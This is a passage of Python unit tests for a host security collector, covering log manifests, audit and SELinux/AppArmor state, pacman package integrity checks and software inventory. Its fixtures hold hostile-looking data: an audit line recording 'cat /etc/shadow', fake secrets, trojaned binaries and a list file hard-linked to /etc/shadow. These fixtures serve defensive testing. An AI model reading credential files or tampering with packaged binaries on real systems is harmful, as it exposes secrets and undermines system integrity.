        Path(self.root, "var").mkdir(exist_ok=True)
        Path(self.root, "var/log").symlink_to("/data/log")
        self.write(
            OWN_MOUNTS,
            b"22 1 8:1 / / rw - ext4 none rw\n23 22 0:9 / /data rw - overlay none rw\n",
        )
        collector = load_collector(self.root)
        self.assertFalse(collector.keeps_creation_times("/var/log"))
        self.assertTrue(collector.keeps_creation_times("/var"))

    def test_a_logs_creation_time_stays_while_the_file_does(self):
        self.write(OWN_MOUNTS, b"22 1 8:1 / / rw - ext4 none rw\n")
        log = Path(self.root, "var/log/app.log")
        self.write("var/log/app.log", b"x" * 100)
        Path(self.root, "var/log/link.log").symlink_to("app.log")

        def manifest():
            records = collect(self.root, ["logging_state"])
            return {r["data"]["path"]: r["data"] for r in named(records, "log_file")}

        first = manifest()
        created = first["/var/log/app.log"]["created"]
        self.assertNotIn("created", first["/var/log/link.log"])
        if created is None:
            self.skipTest("this filesystem or C library gives no creation time")
        self.assertLess(abs(created - time.time()), 600)
        os.utime(str(log), (1, 1))
        os.truncate(str(log), 0)  # cut short: the same file
        self.assertEqual(manifest()["/var/log/app.log"]["created"], created)
        time.sleep(0.05)
        log.unlink()
        log.write_bytes(b"y")  # made anew, whatever its number
        self.assertGreater(manifest()["/var/log/app.log"]["created"], created)

    def test_no_creation_time_from_an_overlay_filesystem(self):
        self.write("var/log/app.log", b"x")
        for root, logs, told in (
            ("overlay", None, False),
            ("fuse.fuse-overlayfs", None, False),
            ("overlay", "ext4", True),  # a volume of its own for the logs
            ("ext4", None, True),
            (None, None, False),  # a mount table that says nothing
        ):
            table = f"22 1 0:20 / / rw - {root} none rw\n" if root else ""
            if logs:
                table += f"23 22 8:1 / /var/log rw - {logs} /dev/sdb1 rw\n"
            self.write(OWN_MOUNTS, table.encode())
            [log] = named(collect(self.root, ["logging_state"]), "log_file")
            created = log["data"]["created"]
            if told and created is None:
                self.skipTest("this filesystem or C library gives no creation time")
            self.assertEqual(created is not None, told, (root, logs))

    def test_a_path_refused_after_lstat_doesnt_end_the_manifest(self):
        collector = load_collector(self.root)
        for name in ("a.log", "b.log"):
            self.write(f"var/log/{name}", b"x")
        whole, asked = collector.path, []

        def path(absolute):
            asked.append(absolute)
            if asked.count("/var/log/a.log") > 1:
                raise collector.UnsafePath(absolute, "a network mount")
            return whole(absolute)

        collector.path = path
        out = io.BytesIO()
        collector.main(settings(["logging_state"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        paths = [r["data"]["path"] for r in named(records, "log_file")]
        self.assertLessEqual({"/var/log/a.log", "/var/log/b.log"}, set(paths))
        self.assertEqual(len(named(records, "log_manifest")), 1)

    def test_no_creation_time_without_ctypes_or_for_another_file(self):
        collector = load_collector(self.root)
        self.write("var/log/app.log", b"x")
        name = str(Path(self.root, "var/log/app.log"))
        read = collector.creation_time_reader()
        self.assertIsNone(read(name, os.lstat(name).st_ino + 1))
        self.assertIsNone(read(name + ".gone", 1))
        collector.ctypes = None
        self.assertIsNone(collector.creation_time_reader()(name, os.lstat(name).st_ino))

    def test_only_audit_records_about_audit_and_selinux_in_the_window(self):
        now, old = int(NOW), int(NOW - 90 * DAY)
        self.write(
            "var/log/audit/audit.log",
            (
                f"type=CONFIG_CHANGE msg=audit({now}.1:1): op=remove_rule auid=0 res=1\n"
                f'type=EXECVE msg=audit({now}.1:2): argc=2 a0="cat" a1="/etc/shadow"\n'
                f'type=USER_LOGIN msg=audit({now}.1:3): acct="eve" res=success\n'
                f"type=MAC_STATUS msg=audit({now}.1:4): enforcing=0 old_enforcing=1\n"
                f"type=DAEMON_END msg=audit({old}.1:5): op=terminate\n"
                f"type=CONFIG_CHANGE msg=audit({now}.1:6): op=x password=hunter2\n"
            ).encode(),
        )
        records = collect(self.root, ["logging_state"])
        [audit] = named(records, "audit_records")
        lines = audit["data"]["lines"]
        self.assertEqual(len(lines), 3)
        self.assertFalse([line for line in lines if "EXECVE" in line or "USER_LOGIN" in line])
        self.assertFalse([line for line in lines if "hunter2" in line])

    def test_selinux_and_apparmor_state_and_config_text(self):
        self.write("sys/fs/selinux/enforce", b"1")
        self.write(
            "sys/kernel/security/apparmor/profiles",
            b"/usr/sbin/cupsd (enforce)\nnginx (complain)\n",
        )
        self.write("etc/systemd/journald.conf", b"[Journal]\nStorage=volatile\n")
        records = collect(self.root, ["logging_state"])
        [state] = named(records, "mac_state")
        self.assertEqual(state["data"]["selinux"], "enforcing")
        self.assertEqual(
            state["data"]["apparmor"]["profiles"],
            {"/usr/sbin/cupsd": "enforce", "nginx": "complain"},
        )
        self.assertIn("/etc/systemd/journald.conf", sources(records))
        self.assertEqual(records[-1]["modules"]["logging_state"]["status"], "ok")

    def test_node_prefixed_records_count_and_the_newest_are_kept(self):
        collector = load_collector(self.root)
        collector.AUDIT_LINES = 3
        now = int(NOW)
        lines = (
            "".join(
                f"node=web01 type=CONFIG_CHANGE msg=audit({now}.1:{n}): op=add_rule key=k{n}\n"
                for n in range(5)
            )
            + f'node=web01 type=EXECVE msg=audit({now}.1:9): a0="x"\n'
        )
        self.write("var/log/audit/audit.log.1", lines.encode())
        self.write(
            "var/log/audit/audit.log",
            f"node=web01 type=DAEMON_END msg=audit({now}.1:10): op=terminate\n".encode(),
        )
        out = io.BytesIO()
        collector.main(settings(["logging_state"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        [audit] = named(records, "audit_records")
        kept = audit["data"]["lines"]
        self.assertEqual(len(kept), 3)
        self.assertTrue(kept[-1].startswith("type=DAEMON_END"))  # newest kept, prefix gone
        self.assertEqual(audit["data"]["older_left_out"], 3)
        self.assertFalse([x for x in kept if "EXECVE" in x])

    def test_a_record_merely_containing_a_wanted_type_is_left_out(self):
        now = int(NOW)
        self.write(
            "var/log/audit/audit.log",
            f'type=USER_CMD msg=audit({now}.1:1): cmd="echo type=CONFIG_CHANGE x" uid=0\n'.encode(),
        )
        [audit] = named(collect(self.root, ["logging_state"]), "audit_records")
        self.assertEqual(audit["data"]["lines"], [])

    def test_the_audit_folder_is_listed_first_and_the_cap_holds(self):
        collector = load_collector(self.root)
        collector.LOG_TREE_ENTRIES = 6
        for n in range(10):
            self.write(f"var/log/aaa/f{n}", b"x")
        self.write("var/log/audit/audit.log", b"x")
        out = io.BytesIO()
        collector.main(settings(["logging_state"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        paths = [r["data"]["path"] for r in named(records, "log_file")]
        self.assertIn("/var/log/audit/audit.log", paths)
        self.assertLessEqual(len(paths), 6)
        self.assertTrue(named(records, "log_manifest")[0]["data"]["truncated"])


def sha256hex(data):
    return hashlib.sha256(data).hexdigest()


class PacmanVerifyTests(FixtureRoot):
    """pacman's local database (plans/arch-omarchy-plan-2026-12-17.md, A.2)."""

    def package(self, folder, desc, mtree, backup=(), files=None):
        base = f"var/lib/pacman/local/{folder}"
        self.write(f"{base}/desc", desc)
        if files is None:
            files = b"%FILES%\nusr/\n\n"
            if backup:
                files += b"%BACKUP%\n" + b"".join(b"%s\t%s\n" % (p, b"0" * 32) for p in backup)
        self.write(f"{base}/files", files)
        self.write(f"{base}/mtree", gzip.compress(mtree))

    def owner(self):
        return f"uid={os.getuid()} gid={os.getgid()}".encode()

    def mtree(self, *lines):
        return b"\n".join(
            [b"#mtree", b"/set type=file " + self.owner() + b" mode=644", *lines, b""]
        )

    def run_with(self, modules, **attributes):
        collector = load_collector(self.root)
        for name, value in attributes.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(settings(modules, module_seconds=5), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def summary(self, records):
        return records_named(records, "package_verify_summary")[0]

    def pacman_fixture(self):
        good, sudoers = b"\x7fELF sudo", b"root ALL=(ALL) ALL\n"
        self.write("usr/bin/sudo", good)
        os.chmod(Path(self.root, "usr/bin/sudo"), 0o4755)  # noqa: S103 - a set-uid program, as packaged
        self.write("usr/bin/visudo", b"\x7fELF trojaned visudo")
        self.write("etc/sudoers", b"edited\n")  # an administrator's edit of a backed-up file
        os.chmod(Path(self.root, "etc/sudoers"), 0o440)
        self.write("usr/share/man/man8/sudo.8", b"manual")
        os.symlink("sudo", Path(self.root, "usr/bin/sudoedit"))
        os.symlink("elsewhere", Path(self.root, "usr/bin/moved"))
        self.write("usr/lib/sudo/plugin.so", b"plugin")
        os.chmod(Path(self.root, "usr/lib/sudo/plugin.so"), 0o666)  # noqa: S103 - writable to all
        self.write("var/lib/pacman/local/ALPM_DB_VERSION", b"9\n")
        mtree = self.mtree(
            b"./.PKGINFO time=1.0 size=5 sha256digest=" + b"0" * 64,
            b"./etc time=1.0 mode=755 type=dir",
            b"./etc/sudoers time=1.0 mode=440 sha256digest=" + sha256hex(sudoers).encode(),
            b"/set mode=755 ignored=" + b"x" * 100,
            b"./usr/bin/sudo time=1.0 mode=4755 sha256digest=" + sha256hex(good).encode(),
            b"./usr/bin/visudo time=1.0 sha256digest=" + sha256hex(b"original").encode(),
            b"./usr/bin/gone time=1.0 sha256digest=" + sha256hex(b"gone").encode(),
            b"./usr/bin/sudoedit time=1.0 mode=777 type=link link=sudo",
            b"./usr/bin/moved time=1.0 mode=777 type=link link=sudo",
            b"./usr/lib/sudo/plugin.so time=1.0 mode=644 sha256digest="
            + sha256hex(b"plugin").encode(),
            b"/set mode=644",
            b"./usr/share/man/man8/sudo.8 time=1.0 sha256digest=" + b"f" * 64,
        )
        self.package(
            "sudo-1.9.17.p2-7",
            b"%NAME%\nsudo\n\n%VERSION%\n1.9.17.p2-7\n\n%ARCH%\nx86_64\n\n%BUILDDATE%\n"
            b"1790000000\n\n%INSTALLDATE%\n1791000000\n\n%PACKAGER%\nSomeone <a@b.example>\n\n"
            b"%VALIDATION%\npgp\n\n",
            mtree,
            backup=(b"etc/sudoers",),
        )

    def test_pacman_sends_only_differences(self):
        self.pacman_fixture()
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r["result"] for r in records_named(records, "package_file_changed")}
        self.assertEqual(
            changed,
            {
                "/usr/bin/visudo": "changed",
                "/usr/bin/gone": "missing",
                "/usr/bin/moved": "link",
                "/usr/lib/sudo/plugin.so": "mode",
            },
        )
        conf = records_named(records, "conffile_changed")
        self.assertEqual([(c["path"], c["result"]) for c in conf], [("/etc/sudoers", "changed")])
        summary = self.summary(records)
        self.assertEqual(summary["manager"], "pacman")
        self.assertEqual(summary["packages"], 1)
        self.assertEqual(summary["malformed_lines"], 0)
        self.assertEqual(summary["files_result"]["not_hashed"], 1)  # the manual
        self.assertTrue(summary["complete"])
        self.assertEqual(summary["critical_checked"], summary["critical_files"])
        self.assertEqual(
            records_named(records, "package_managers")[0],
            {"rpm": [], "dpkg": False, "pacman": True},
        )
        self.assertEqual(sources(records), {})  # no file content is sent
        self.assertNotIn("a@b.example", json.dumps(records))
        stores = {r["path"] for r in records_named(records, "checksum_store")}
        self.assertIn("/var/lib/pacman/local/sudo-1.9.17.p2-7/mtree", stores)
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "ok")

    def test_a_package_s_own_declarations_are_sent_only_as_packaged(self):
        rules = b"# journal\nz /var/log/journal 2755 root systemd-journal - -\n\n"
        table = b"$command_directory/postdrop:f:root:$setgid_group:2755:u\n"
        self.write("usr/lib/tmpfiles.d/systemd.conf", rules)
        self.write("usr/lib/tmpfiles.d/edited.conf", b"z /usr/bin/bash 4755\n")
        self.write("etc/postfix/postfix-files", table)
        self.write("var/lib/pacman/local/ALPM_DB_VERSION", b"9\n")
        mtree = self.mtree(
            b"./usr/lib/tmpfiles.d/systemd.conf time=1.0 sha256digest=" + sha256hex(rules).encode(),
            b"./usr/lib/tmpfiles.d/edited.conf time=1.0 sha256digest=" + sha256hex(b"x").encode(),
            b"./etc/postfix/postfix-files time=1.0 sha256digest=" + sha256hex(table).encode(),
        )
        self.package(
            "systemd-259-1",
            b"%NAME%\nsystemd\n\n%VERSION%\n259-1\n\n%ARCH%\nx86_64\n\n",
            mtree,
        )
        self.write("usr/lib/tmpfiles.d/long.conf", b"z /x " + b"a" * 600 + b"\n")
        os.makedirs(Path(self.root, "etc/tmpfiles.d"))
        os.symlink("/dev/null", Path(self.root, "etc/tmpfiles.d/masked.conf"))
        records = collect(self.root, ["package_verify"])
        sent = {r["path"]: r for r in records_named(records, "declared_state_file")}
        self.assertEqual(
            sent,
            {
                # Its package's: the fields the check reads, never the argument.
                "/usr/lib/tmpfiles.d/systemd.conf": {
                    "path": "/usr/lib/tmpfiles.d/systemd.conf",
                    "package": "systemd",
                    "lines": ["z /var/log/journal 2755 root systemd-journal"],
                },
                "/etc/postfix/postfix-files": {
                    "path": "/etc/postfix/postfix-files",
                    "package": "systemd",  # the fixture's one package lists it
                    "lines": ["$command_directory/postdrop:f:root:$setgid_group:2755"],
                },
                # Not its package's: each line's type and path only.
                "/usr/lib/tmpfiles.d/edited.conf": {
                    "path": "/usr/lib/tmpfiles.d/edited.conf",
                    "lines": ["z /usr/bin/bash"],
                },
                "/usr/lib/tmpfiles.d/long.conf": {
                    "path": "/usr/lib/tmpfiles.d/long.conf",
                    "unreadable": "a line over the limit",
                },
                "/etc/tmpfiles.d/masked.conf": {"path": "/etc/tmpfiles.d/masked.conf", "lines": []},
            },
        )

    def test_a_pacman_mode_difference_carries_the_file_s_whole_state(self):
        self.pacman_fixture()
        records = collect(self.root, ["package_verify"])
        plugin = [
            r
            for r in records_named(records, "package_file_changed")
            if r["path"].endswith("plugin.so")
        ][0]
        self.assertEqual(
            (plugin["now_mode"], plugin["uid"], plugin["gid"]), ("100666", os.getuid(), os.getgid())
        )

    def test_a_pacman_mode_difference_says_whether_an_access_list_is_behind_it(self):
        """`setfacl -m u:33:rw` shows as the group's write bit, though the group gained nothing."""
        self.pacman_fixture()
        plugin = Path(self.root, "usr/lib/sudo/plugin.so")

        def sent():
            records = collect(self.root, ["package_verify"])
            [change] = [
                r
                for r in records_named(records, "package_file_changed")
                if r["path"].endswith("plugin.so")
            ]
            return change

        everyone = 0xFFFFFFFF
        entries = [(1, 6, everyone), (2, 6, 33), (4, 4, everyone), (16, 6, everyone)]
        entries.append((32, 4, everyone))
        access_list = struct.pack("<I", 2) + b"".join(struct.pack("<HHI", *e) for e in entries)
        plugin.chmod(0o644)
        try:
            os.setxattr(plugin, "system.posix_acl_access", access_list)
        except OSError as exc:
            self.skipTest(f"no access lists on this file system: {exc}")
        self.assertEqual((sent()["now_mode"], sent()["access_list"]), ("100664", True))
        os.removexattr(plugin, "system.posix_acl_access")
        plugin.chmod(0o664)
        self.assertEqual((sent()["now_mode"], sent()["access_list"]), ("100664", False))
        unsupported = OSError(errno.ENOTSUP, "not supported")
        from unittest import mock

        with mock.patch.object(os, "getxattr", side_effect=unsupported):
            self.assertIsNone(sent()["access_list"])  # it may keep another kind

    def test_a_package_with_an_epoch_is_checked(self):
        self.write("usr/bin/go", b"trojaned")
        self.package(
            "go-2:1.25.5-1",
            b"%NAME%\ngo\n\n%VERSION%\n2:1.25.5-1\n\n",
            self.mtree(b"./usr/bin/go mode=755 sha256digest=" + sha256hex(b"go").encode()),
        )
        os.chmod(Path(self.root, "usr/bin/go"), 0o755)  # noqa: S103 - a program, as packaged
        records = collect(self.root, ["package_verify"])
        [change] = records_named(records, "package_file_changed")
        self.assertEqual((change["path"], change["result"]), ("/usr/bin/go", "changed"))
        self.assertEqual(self.summary(records)["packages"], 1)

    def test_owner_type_and_escaped_names(self):
        self.write("usr/bin/café", b"x")
        Path(self.root, "usr/bin/wasdir").mkdir(parents=True)
        self.write("usr/bin/owned", b"y")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n%VERSION%\n1-1\n\n",
            self.mtree(
                b"./usr/bin/caf\\303\\251 sha256digest=" + sha256hex(b"x").encode(),
                b"./usr/bin/wasdir sha256digest=" + sha256hex(b"z").encode(),
                b"./usr/bin/owned uid=0 gid=0 sha256digest=" + sha256hex(b"y").encode(),
            ),
        )
        records = collect(self.root, ["package_verify"])
        results = {}
        for r in records_named(records, "package_file_changed"):
            results.setdefault(r["path"], set()).add(r["result"])
        self.assertNotIn("/usr/bin/café", results)  # the octal escape names the file there
        self.assertEqual(results["/usr/bin/wasdir"], {"mode"})  # its type, in the whole mode
        if os.getuid() != 0:
            self.assertEqual(results["/usr/bin/owned"], {"owner", "group"})

    def test_names_pacman_never_installs_are_malformed_not_fatal(self):
        self.write("usr/bin/real", b"real")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                b"./usr/bin/x\\000y sha256digest=" + b"a" * 64,
                b"./../../etc/x sha256digest=" + b"a" * 64,
                b"./usr//bin sha256digest=" + b"a" * 64,
                b"./usr/./bin sha256digest=" + b"a" * 64,
                b"usr/bin/noprefix sha256digest=" + b"a" * 64,
                b"./usr/bin/nokey nokey",
                b"./usr/bin/real sha256digest=" + sha256hex(b"real").encode(),
            ),
        )
        records = collect(self.root, ["package_verify"])
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "ok")
        summary = self.summary(records)
        self.assertEqual(summary["malformed_lines"], 6)
        self.assertEqual(summary["files"], 1)
        self.assertFalse(summary["complete"])

    def test_md5_only_and_digestless_files(self):
        self.write("usr/bin/old", b"old")
        self.write("usr/bin/bare", b"bare")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                b"./usr/bin/old md5digest=" + md5hex(b"older").encode(),
                b"./usr/bin/bare time=1.0",
            ),
        )
        records = collect(self.root, ["package_verify"])
        [change] = records_named(records, "package_file_changed")
        self.assertEqual((change["path"], change["result"]), ("/usr/bin/old", "changed"))
        summary = self.summary(records)
        self.assertEqual(summary["files_result"]["no_digest"], 1)
        self.assertFalse(summary["complete"])  # one file's contents went unchecked

    def test_unset_and_long_set_lines(self):
        self.write("usr/bin/a", b"a")
        os.chmod(Path(self.root, "usr/bin/a"), 0o600)
        keys = b" ".join(b"k%d=v" % i for i in range(5000))  # within one line's cap
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                b"/set " + keys,
                b"/unset mode",
                b"./usr/bin/a sha256digest=" + sha256hex(b"a").encode(),
            ),
        )
        records = collect(self.root, ["package_verify"])
        self.assertEqual(records_named(records, "package_file_changed"), [])  # no mode to check
        self.assertTrue(self.summary(records)["complete"])

    def test_a_symlinked_or_oddly_named_folder_is_a_gap(self):
        self.package("real-1-1", b"%NAME%\nreal\n\n", self.mtree())
        Path(self.root, "elsewhere/fake-1-1").mkdir(parents=True)
        os.symlink(
            Path(self.root, "elsewhere/fake-1-1"), Path(self.root, "var/lib/pacman/local/link-1-1")
        )
        Path(self.root, "var/lib/pacman/local/bad name-1-1").mkdir()
        records = collect(self.root, ["package_verify"])
        summary = self.summary(records)
        self.assertEqual(sorted(summary["lists_unreadable"]), ["bad name-1-1", "link-1-1"])
        self.assertFalse(summary["complete"])

    def test_lists_hard_linked_to_a_protected_file_are_never_read(self):
        self.write("etc/shadow", b"%VERSION%\nroot:$6$secret\n")
        Path(self.root, "var/lib/pacman/local/x-1-1").mkdir(parents=True)
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "var/lib/pacman/local/x-1-1/desc"))
        records = collect(self.root, ["package_verify", "software"])
        self.assertNotIn("secret", json.dumps(records))
        self.assertEqual(self.summary(records)["lists_unreadable"], ["x-1-1"])

    def test_a_missing_mtree_or_files_list_is_a_gap(self):
        self.package("a-1-1", b"%NAME%\na\n\n", self.mtree())
        Path(self.root, "var/lib/pacman/local/a-1-1/mtree").unlink()
        self.package("b-1-1", b"%NAME%\nb\n\n", self.mtree())
        Path(self.root, "var/lib/pacman/local/b-1-1/files").unlink()
        self.package("c-1-1", b"%NAME%\nc\n\n", b"")
        self.write("var/lib/pacman/local/c-1-1/mtree", b"not gzip")
        self.package("d-1-1", b"%NAME%\nd\n\n", b"")  # gzip of nothing
        self.package("e-1-1", b"%NAME%\ne\n\n", b"")
        self.write("var/lib/pacman/local/e-1-1/mtree", b"")  # zero bytes
        self.package("f-1-1", b"%NAME%\nf\n\n", b"./usr/x sha256digest=" + b"a" * 64 + b"\n")
        summary = self.summary(collect(self.root, ["package_verify"]))
        self.assertEqual(
            sorted(summary["lists_unreadable"]),
            ["a-1-1", "b-1-1", "c-1-1", "d-1-1", "e-1-1", "f-1-1"],
        )
        self.assertFalse(summary["complete"])

    def test_a_cut_files_list_is_a_gap_not_a_program_change(self):
        self.write("etc/x.conf", b"edited")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(b"./etc/x.conf sha256digest=" + sha256hex(b"orig").encode()),
            files=b"%FILES%\n" + b"usr/share/x\n" * 50 + b"%BACKUP%\netc/x.conf\t0\n",
        )
        records = self.run_with(["package_verify"], PACMAN_FILES_BYTES=100)
        self.assertEqual(records_named(records, "package_file_changed"), [])
        self.assertEqual(self.summary(records)["lists_truncated"], ["x-1-1"])

    def test_a_line_of_blanks_is_skipped(self):
        self.write("usr/bin/a", b"a")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(b"   \t", b"./usr/bin/a sha256digest=" + sha256hex(b"a").encode()),
        )
        records = collect(self.root, ["package_verify"])
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "ok")
        self.assertTrue(self.summary(records)["complete"])

    def test_many_backed_up_files_are_all_kept(self):
        names = [b"etc/x%d.conf" % i for i in range(100)]
        for name in names:
            self.write(name.decode(), b"edited")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                *(b"./" + n + b" sha256digest=" + sha256hex(b"orig").encode() for n in names)
            ),
            backup=names,
        )
        records = collect(self.root, ["package_verify"])
        self.assertEqual(records_named(records, "package_file_changed"), [])
        self.assertEqual(len(records_named(records, "conffile_changed")), 100)

    def test_an_over_long_line_in_the_files_list_is_a_gap(self):
        self.write("etc/x.conf", b"edited")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(b"./etc/x.conf sha256digest=" + sha256hex(b"orig").encode()),
            files=b"%BACKUP%\n" + b"y" * 300 + b"\netc/x.conf\t0\n",
        )
        records = self.run_with(["package_verify"], PACMAN_LINE_BYTES=100)
        self.assertEqual(records_named(records, "package_file_changed"), [])
        self.assertEqual(self.summary(records)["lists_truncated"], ["x-1-1"])

    def test_a_huge_mtree_is_cut_not_read_whole(self):
        line = b"./usr/x sha256digest=" + b"a" * 64 + b"\n"
        self.package("x-1-1", b"%NAME%\nx\n\n", b"#mtree\n/set type=file mode=644\n" + line * 10)
        records = self.run_with(["package_verify"], PACMAN_MTREE_BYTES=200)
        summary = self.summary(records)
        self.assertEqual(summary["lists_truncated"], ["x-1-1"])
        self.assertFalse(summary["complete"])

    def test_the_file_budget_stops_parsing_early(self):
        lines = [b"./usr/f%d sha256digest=%s" % (i, b"a" * 64) for i in range(50)]
        self.package("x-1-1", b"%NAME%\nx\n\n", self.mtree(*lines))
        records = self.run_with(["package_verify"], MAX_PACKAGE_FILES=10)
        summary = self.summary(records)
        self.assertEqual(summary["files"], 10)
        self.assertEqual(summary["lists_truncated"], ["x-1-1"])

    def test_an_over_long_line_is_skipped_not_held(self):
        self.write("usr/bin/a", b"a")
        long_line = b"./usr/" + b"y" * 200 + b" sha256digest=" + b"a" * 64
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(long_line, b"./usr/bin/a sha256digest=" + sha256hex(b"a").encode()),
        )
        records = self.run_with(["package_verify"], PACMAN_LINE_BYTES=100)
        summary = self.summary(records)
        self.assertEqual((summary["files"], summary["malformed_lines"]), (1, 1))

    def test_shared_directories_are_checked_once(self):
        Path(self.root, "usr/lib").mkdir(parents=True)
        for name in ("a", "b"):
            self.package(
                f"{name}-1-1",
                b"%NAME%\n" + name.encode() + b"\n\n",
                self.mtree(b"./usr/lib type=dir"),
            )
        self.assertEqual(self.summary(collect(self.root, ["package_verify"]))["files"], 1)

    def test_no_extract_and_no_upgrade_from_pacman_conf(self):
        self.write(
            "etc/pacman.conf",
            b"[options]\nNoExtract = usr/share/man/* !usr/share/man/keep # a note\n"
            b"Include = /etc/pacman.d/options.conf\n",
        )
        self.write("etc/pacman.d/options.conf", b"NoUpgrade = etc/kept.conf\n")
        self.write("etc/kept.conf", b"edited")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                b"./usr/share/man/man1/x.1 sha256digest=" + b"a" * 64,
                b"./usr/share/man/keep sha256digest=" + b"a" * 64,
                b"./etc/kept.conf sha256digest=" + sha256hex(b"orig").encode(),
            ),
        )
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r["result"] for r in records_named(records, "package_file_changed")}
        self.assertEqual(changed, {"/usr/share/man/keep": "missing"})
        conf = records_named(records, "conffile_changed")
        self.assertEqual([c["path"] for c in conf], ["/etc/kept.conf"])
        self.assertEqual(self.summary(records)["files_result"]["excluded"], 1)

    def test_an_include_is_read_where_it_stands(self):
        # pacman: the included pattern first, then the line after the Include takes one back.
        self.write(
            "etc/pacman.conf",
            b"[options]\nInclude = /etc/pacman.d/options.conf\nNoExtract = !usr/share/man/keep\n",
        )
        self.write("etc/pacman.d/options.conf", b"NoExtract = usr/share/man/*\n")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(
                b"./usr/share/man/gone sha256digest=" + b"a" * 64,
                b"./usr/share/man/keep sha256digest=" + b"a" * 64,
            ),
        )
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r["result"] for r in records_named(records, "package_file_changed")}
        self.assertEqual(changed, {"/usr/share/man/keep": "missing"})

    def test_a_file_included_twice_is_read_again_where_it_stands(self):
        # pacman: [!keep, keep, !keep]: the last says keep is installed, so its absence counts.
        self.write(
            "etc/pacman.conf",
            b"[options]\nInclude = /etc/pacman.d/a.conf\nNoExtract = usr/share/man/keep\n"
            b"Include = /etc/pacman.d/a.conf\n",
        )
        self.write("etc/pacman.d/a.conf", b"NoExtract = !usr/share/man/keep\n")
        self.package(
            "x-1-1",
            b"%NAME%\nx\n\n",
            self.mtree(b"./usr/share/man/keep sha256digest=" + b"a" * 64),
        )
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r["result"] for r in records_named(records, "package_file_changed")}
        self.assertEqual(changed, {"/usr/share/man/keep": "missing"})

    def test_parsing_stops_when_time_runs_out(self):
        lines = [b"./usr/f%d sha256digest=%s" % (i, b"a" * 64) for i in range(10000)]
        self.package("x-1-1", b"%NAME%\nx\n\n", self.mtree(*lines))
        collector = load_collector(self.root)
        collector.Run.check_time = lambda run: (_ for _ in ()).throw(collector.ModuleTimeout())
        out = io.BytesIO()
        collector.main(settings(["package_verify"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "timeout")

    def test_pacman_packages_for_the_inventory(self):
        self.pacman_fixture()
        self.package(
            "mailpit-1.35.0-1",
            b"%NAME%\nmailpit\n\n%VERSION%\n1.35.0-1\n\n%ARCH%\nx86_64\n\n%BUILDDATE%\n5\n\n"
            b"%INSTALLDATE%\n6\n\n%PACKAGER%\nJohn Q <private@home.example>\n\n%VALIDATION%\n"
            b"none\n\n%REASON%\n1\n\n",
            b"",
        )
        records = collect(self.root, ["software"])
        found = {r["data"]["name"]: r["data"] for r in named(records, "package")}
        self.assertEqual(found["sudo"]["version"], "1.9.17.p2-7")
        self.assertEqual(found["sudo"]["manager"], "pacman")
        self.assertEqual(
            (found["sudo"]["installed"], found["sudo"]["built"]), (1791000000, 1790000000)
        )
        self.assertEqual(found["sudo"]["validation"], "pgp")
        self.assertEqual((found["mailpit"]["validation"], found["mailpit"]["reason"]), ("none", 1))
        self.assertNotIn("private@home.example", json.dumps(records))


# --- PR 2.6: software ---------------------------------------------------------------------


class SoftwareTests(FixtureRoot):
    def test_dpkg_packages_with_their_install_times(self):
        self.write(
            "var/lib/dpkg/status",
            b"Package: bash\nStatus: install ok installed\nArchitecture: amd64\nVersion: 5.2\n\n"
            b"Package: gone\nStatus: deinstall ok config-files\nArchitecture: amd64\n"
            b"Version: 1\n\n",
        )
        self.write("var/lib/dpkg/info/bash:amd64.list", b"/bin/bash\n", age_days=2)
        records = collect(self.root, ["software"])
        [bash] = named(records, "package")
        self.assertEqual((bash["data"]["name"], bash["data"]["version"]), ("bash", "5.2"))
        self.assertAlmostEqual(bash["data"]["installed"], NOW - 2 * DAY, delta=5)

    def test_rpm_packages_read_from_its_database_without_writing(self):
        import sqlite3

        db = Path(self.root, "var/lib/rpm/rpmdb.sqlite")
        db.parent.mkdir(parents=True)
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        blob = rpm_header(
            [
                (1000, 6, "nmap"),
                (1001, 6, "7.92"),
                (1002, 6, "1.el9"),
                (1022, 6, "x86_64"),
                (1008, 4, [1700000000]),
            ]
        )
        connection.execute("INSERT INTO Packages (blob) VALUES (?)", (blob,))
        connection.commit()
        connection.close()
        before = sorted(os.listdir(db.parent))
        records = collect(self.root, ["software"])
        [nmap] = named(records, "package")
        self.assertEqual(nmap["data"]["version"], "7.92-1.el9")
        self.assertEqual(nmap["data"]["installed"], 1700000000)
        self.assertEqual(sorted(os.listdir(db.parent)), before)  # no -shm, no -wal

    def test_repositories_as_text_keys_as_hashes_and_global_packages(self):
        self.write("var/lib/dpkg/status", b"")
        self.write(
            "etc/apt/sources.list.d/x.list", b"deb https://u:secretpw@repo.example/ x main\n"
        )
        self.write("etc/apt/keyrings/x.gpg", b"KEYBYTES-NOT-TO-SEND")
        self.write(
